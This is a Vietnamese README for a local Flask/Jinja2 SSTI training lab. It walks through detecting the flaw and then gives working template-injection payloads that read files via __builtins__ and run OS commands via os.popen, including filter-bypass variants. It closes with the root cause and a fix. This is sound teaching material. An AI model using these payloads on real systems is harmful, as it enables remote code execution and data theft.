# SSTI Demo Lab (Flask / Jinja2)

Lab minh họa lỗ hổng **Server-Side Template Injection (SSTI)** trên framework **Flask** sử dụng template engine **Jinja2**.

## Mục tiêu bài lab

1. Phát hiện lỗ hổng SSTI tại tham số `message`.
2. Xác định chính xác template engine mà server đang sử dụng (Jinja2).
3. Khai thác lỗ hổng để **đọc nội dung file `xinchao.txt`** và **thực thi lệnh hệ thống (RCE)**.

## Cấu trúc thư mục

- `app.py`: Ứng dụng Flask chứa lỗ hổng SSTI tại tham số `message`.
- `xinchao.txt`: File mục tiêu nằm cùng thư mục với `app.py` (nội dung: `hello`).

## Hướng dẫn chạy lab

1. Cài đặt Flask (nếu chưa có):
   ```bash
   pip install flask
   ```
2. Di chuyển vào thư mục `lab` và khởi chạy server:
   ```bash
   python app.py
   ```
   > **Lưu ý:** Cần chạy `python app.py` ngay trong thư mục `lab` để đường dẫn tương đối tới `xinchao.txt` khớp với thư mục làm việc hiện tại.
3. Truy cập trình duyệt tại:
   ```
   http://127.0.0.1:5000/
   ```

---

## Hướng dẫn giải lab từng bước (Walkthrough)

### Bước 1: Quan sát chức năng và điểm nhập dữ liệu

1. Mở `http://127.0.0.1:5000/` trên trình duyệt.
2. Nhấn vào nút **"Kiểm tra tồn kho"**, URL sẽ chuyển thành:
   ```
   http://127.0.0.1:5000/?message=Rất tiếc, sản phẩm này hiện đã hết hàng!
   ```
3. Giá trị của tham số `message` trên URL được hiển thị trực tiếp trong khung **Thông báo:** trên trang web. Đây là điểm nghi ngờ có thể chèn payload.

### Bước 2: Kiểm tra lỗ hổng SSTI (Detection)

Thử truyền một biểu thức toán học nằm trong cặp ngoặc nhọn `{{ ... }}` vào tham số `message`:

```
http://127.0.0.1:5000/?message={{7*7}}
```

- **Kết quả:** Khung thông báo hiển thị `49` thay vì chuỗi `{{7*7}}`.
- **Kết luận:** Server đã biên dịch và thực thi biểu thức phía sau → **Có lỗ hổng SSTI**.

### Bước 3: Xác định Template Engine (Identify)

Để biết server đang dùng template engine nào, thử biểu thức đặc trưng của Python/Jinja2:

```
http://127.0.0.1:5000/?message={{7*'7'}}
```

- **Kết quả:** Server trả về `7777777` (lặp chuỗi `'7'` 7 lần — đặc trưng của Python).
- Kiểm tra thêm đối tượng toàn cục của Flask:
  ```
  http://127.0.0.1:5000/?message={{config}}
  ```
  Server in ra thông tin cấu hình của Flask (`<Config ...>`), xác nhận chính xác backend là **Flask / Jinja2**.

### Bước 4: Khai thác — Đọc file `xinchao.txt` & Thực thi lệnh (RCE)

Trong Jinja2, các hàm/đối tượng tích hợp sẵn (như `lipsum`, `cycler`, `request`) đều là đối tượng Python. Thông qua thuộc tính `__globals__`, ta có thể truy cập ngược ra module `os` hoặc `__builtins__` để đọc file và chạy lệnh hệ thống.

#### Cách 1: Đọc trực tiếp file `xinchao.txt` (chạy được trên cả Windows và Linux)

Dán URL sau vào trình duyệt:

```
http://127.0.0.1:5000/?message={{lipsum.__globals__['__builtins__']['open']('xinchao.txt').read()}}
```

- **Kết quả:** Khung **Thông báo:** hiển thị `hello` (nội dung của `xinchao.txt`).

#### Cách 2: Thực thi lệnh hệ thống (RCE) qua `os.popen()`

Kiểm tra user hiện tại trên máy chủ:

```
http://127.0.0.1:5000/?message={{lipsum.__globals__['os'].popen('whoami').read()}}
```

Hoặc đọc file `xinchao.txt` bằng lệnh shell:
- **Windows:**
  ```
  http://127.0.0.1:5000/?message={{lipsum.__globals__['os'].popen('type xinchao.txt').read()}}
  ```
- **Linux / macOS:**
  ```
  http://127.0.0.1:5000/?message={{lipsum.__globals__['os'].popen('cat xinchao.txt').read()}}
  ```

Một số payload RCE thay thế tương đương (dùng khi một số từ khóa bị chặn):
- Qua `cycler`:
  ```
  {{cycler.__init__.__globals__.os.popen('whoami').read()}}
  ```
- Qua `request`:
  ```
  {{request.application.__globals__.__builtins__.__import__('os').popen('whoami').read()}}
  ```

> **Mẹo khi test với `curl` hoặc Burp Suite:** Nếu lệnh shell có chứa ký tự đặc biệt (`&`, `+`, khoảng trắng...), trình duyệt hoặc URL có thể hiểu nhầm thành phân tách tham số. Hãy URL-encode payload (trong Burp Repeater bôi đen payload rồi bấm `Ctrl+U`) hoặc dùng `curl`:
> ```bash
> curl -G "http://127.0.0.1:5000/" --data-urlencode "message={{lipsum.__globals__['os'].popen('whoami').read()}}"
> ```

---

## Phân tích nguyên nhân lỗ hổng

Trong `app.py`, route `/` lấy dữ liệu từ query parameter `message` và nối trực tiếp vào chuỗi HTML template trước khi gọi `render_template_string()`:

```python
user_message = request.args.get('message', '')
vulnerable_template = BASE_TEMPLATE.replace("{USER_INPUT}", user_message)
return render_template_string(vulnerable_template, message=bool(user_message))
```

Vì `user_message` được ghép thẳng vào chuỗi template trước bước biên dịch, Jinja2 coi input của người dùng là mã template hợp lệ và thực thi mọi biểu thức bên trong `{{ ... }}` hoặc `{% ... %}`.

## Cách khắc phục

Không bao giờ nối trực tiếp dữ liệu người dùng vào chuỗi template. Hãy truyền dữ liệu qua biến ngữ cảnh (context variable) để Jinja2 chỉ xem đó là dữ liệu thuần và tự động escape:

1. Trong `BASE_TEMPLATE`, thay `""" + "{USER_INPUT}" + """` bằng `{{ message }}`.
2. Render template an toàn:
   ```python
   return render_template_string(BASE_TEMPLATE, message=user_message)
   ```
